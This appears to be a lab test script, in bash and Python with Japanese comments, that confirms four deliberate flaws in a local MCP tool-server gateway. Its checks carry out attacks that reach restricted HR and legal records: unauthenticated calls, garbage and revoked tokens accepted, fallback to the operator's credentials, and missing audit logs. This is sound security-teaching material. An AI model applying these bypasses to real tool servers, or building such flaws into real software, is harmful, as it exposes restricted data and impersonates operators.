#!/usr/bin/env bash
# 脆弱な構成で、4つの観点の欠陥が実際に起きることを確かめる（127.0.0.1 の演習環境専用）。
# 1項目でも期待と違えば非ゼロで止まる。Python の assert は使わない（-O で消えるため）。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-25700}"
BASE_URL="http://127.0.0.1:${PORT}"
RUN_ID="$(date +%s)-${RANDOM}"
export BASE_URL RUN_ID

for cmd in curl python3 docker; do
  if ! command -v "$cmd" >/dev/null 2>&1; then
    echo "ERROR: required command not found: ${cmd}" >&2
    exit 1
  fi
done

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-tool-hub-lab" and d.get("seed")=="tool-hub-v1" and d.get("upstream")=="ok" else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-tool-hub-lab did not become ready on ${BASE_URL} (not started, or another service on this port?)" >&2
  exit 1
fi

python3 - <<'PY'
import json, os, secrets, subprocess, sys, urllib.error, urllib.request

BASE = os.environ["BASE_URL"]
RUN_ID = os.environ["RUN_ID"]
HR_MARKER = "HR-LAB-5521"
LEGAL_MARKER = "LEGAL-LAB-3308"
TOK_ALICE = "lab-gw-alice-3b9e71c2"
TOK_ALICE_OLD = "lab-gw-alice-old-52c7e9d1"   # ローテーションで失効させた旧トークン
PAT_ALICE_TRACKER = "trk-pat-alice-6f2d"       # 外部サービス向けの個人トークン（ツールサーバー宛てではない）
AUDIT_PATH = "/var/lib/labhub/audit/tool_audit.jsonl"


def fail(msg):
    print(f"FAIL: {msg}", file=sys.stderr)
    sys.exit(1)


def mcp(method, params=None, auth_header=None):
    payload = {"jsonrpc": "2.0", "id": secrets.randbelow(10**6), "method": method}
    if params is not None:
        payload["params"] = params
    req = urllib.request.Request(BASE + "/mcp", data=json.dumps(payload).encode("utf-8"), method="POST")
    req.add_header("Content-Type", "application/json")
    if auth_header is not None:
        req.add_header("Authorization", auth_header)
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            return r.status, json.loads(r.read().decode("utf-8") or "null")
    except urllib.error.HTTPError as e:
        raw = e.read().decode("utf-8", "replace")
        try:
            return e.code, json.loads(raw)
        except ValueError:
            return e.code, raw
    except (urllib.error.URLError, OSError) as e:
        fail(f"connection error: {e}")


def call_tool(name, args, auth_header=None):
    return mcp("tools/call", {"name": name, "arguments": args}, auth_header)


def tool_text(st, body):
    """tools/call が成功したときの本文（失敗・拒否なら None）。"""
    if st != 200 or not isinstance(body, dict):
        return None
    res = body.get("result")
    if not isinstance(res, dict) or res.get("isError") is not False:
        return None
    return "".join(c.get("text", "") for c in res.get("content", []) if isinstance(c, dict))


def dc_exec(service, code):
    p = subprocess.run(["docker", "compose", "exec", "-T", service, "python3", "-c", code],
                       capture_output=True, text=True, timeout=60)
    if p.returncode != 0:
        fail(f"docker compose exec {service} failed (rc={p.returncode}): {p.stderr.strip()[-300:]}")
    return p.stdout


def upstream_lab(path):
    out = dc_exec("upstream", "import urllib.request,sys; sys.stdout.write(urllib.request.urlopen('http://127.0.0.1:9000" + path + "', timeout=5).read().decode())")
    try:
        return json.loads(out)
    except ValueError:
        fail(f"could not parse upstream {path}: {out[:200]}")


def received_since(seq):
    return upstream_lab(f"/_lab/received?since={seq}")["entries"]


def received_total():
    return upstream_lab("/_lab/received?since=0")["total"]


def audit_lines():
    out = dc_exec("gateway", "import os,sys; p=%r; sys.stdout.write(open(p, encoding='utf-8').read() if os.path.exists(p) else '')" % AUDIT_PATH)
    return [ln for ln in out.splitlines() if ln.strip()]


service_accounts = {a["name"] for a in upstream_lab("/_lab/accounts")["accounts"] if a["kind"] == "service"}
if not service_accounts:
    fail("upstream reports no service accounts")
audit_before = len(audit_lines())

print("=== [1] Layer 1: the HTTP endpoint accepts requests that carry no credential ===")
for label, header in (("no Authorization header", None), ("empty Bearer", "Bearer ")):
    st, body = mcp("tools/list", {}, header)
    if st != 200 or not isinstance(body, dict) or not body.get("result", {}).get("tools"):
        fail(f"expected tools/list to succeed with {label}, got {st} {body}")
    seq = received_total()
    st, body = call_tool("tracker_get_issue", {"key": "HR-7"}, header)
    text = tool_text(st, body)
    if text is None or HR_MARKER not in text:
        fail(f"expected restricted issue HR-7 to be returned with {label}, got {st} {body}")
    actors = {e["actor"] for e in received_since(seq)}
    if not actors or not actors <= service_accounts:
        fail(f"expected the upstream call to be made as the operator's service account, got actors {actors}")
    print(f"REPRODUCED Layer 1: {label} -> tools/list HTTP 200 and restricted issue HR-7 returned (upstream actor: {sorted(actors)})")

# 書き込み：認証の無い要求で書いたコメントが、外部サービス側では運用者の操作として残る
seq = received_total()
st, body = call_tool("tracker_add_comment", {"key": "OPS-1", "body": f"reproduce {RUN_ID}"}, None)
text = tool_text(st, body)
if text is None:
    fail(f"expected unauthenticated comment to be written, got {st} {body}")
author = json.loads(text).get("author")
if author not in service_accounts:
    fail(f"expected the comment author to be the operator's service account, got {author!r}")
print(f"REPRODUCED write: an unauthenticated caller posted a comment on OPS-1; the upstream service records the author as {author!r}")

print("=== [2] Layer 3: the token verifier accepts any non-empty token ===")
garbage = "Bearer " + secrets.token_urlsafe(18)
st, body = call_tool("tracker_get_issue", {"key": "HR-7"}, garbage)
text = tool_text(st, body)
if text is None or HR_MARKER not in text:
    fail(f"expected a random garbage Bearer token to reach HR-7, got {st} {body}")
print("REPRODUCED Layer 3: a random garbage Bearer token was accepted and HR-7 was returned through the operator's account")

st, body = call_tool("tracker_get_issue", {"key": "HR-7"}, f"Bearer {PAT_ALICE_TRACKER}")
text = tool_text(st, body)
if text is None or HR_MARKER not in text:
    fail(f"expected a token issued for another service to be accepted, got {st} {body}")
print("REPRODUCED Layer 3: a personal token issued for the upstream service (not for this server) was accepted as well")

seq = received_total()
st, body = call_tool("tracker_get_issue", {"key": "OPS-1"}, f"Bearer {TOK_ALICE_OLD}")
text = tool_text(st, body)
actors = {e["actor"] for e in received_since(seq)}
if text is None or actors != {"alice"}:
    fail(f"expected the revoked old token to still act as alice, got {st} {body} actors={actors}")
print("REPRODUCED Layer 3: the revoked (rotated-out) old token still acts as alice")

print("=== [3] Layer 2: a request without the user's own credential falls back to the operator's credential ===")
seq = received_total()
st, body = call_tool("docs_get_page", {"page_id": 9}, f"Bearer {TOK_ALICE}")
text = tool_text(st, body)
if text is None or LEGAL_MARKER not in text:
    fail(f"expected alice (no linked docs account) to read the legal-only page 9, got {st} {body}")
actors = {(e["service"], e["actor"]) for e in received_since(seq)}
if not actors or not all(svc == "docs" and a in service_accounts for svc, a in actors):
    fail(f"expected the docs call to be made as the operator's service account, got {actors}")
print(f"REPRODUCED Layer 2: alice has no linked docs account, yet page 9 (legal only) was read via {sorted(actors)}")

print("=== [4] Layer 4: tool calls are not recorded on the tool server side ===")
audit_after = len(audit_lines())
if audit_after != audit_before:
    fail(f"expected no new audit lines on the vulnerable build (before={audit_before}, after={audit_after})")
print(f"REPRODUCED Layer 4: several tool calls (allowed and attacker-driven), new lines in {AUDIT_PATH} = 0")
print("ALL VULNERABILITY REPRODUCTION CHECKS PASSED")
PY
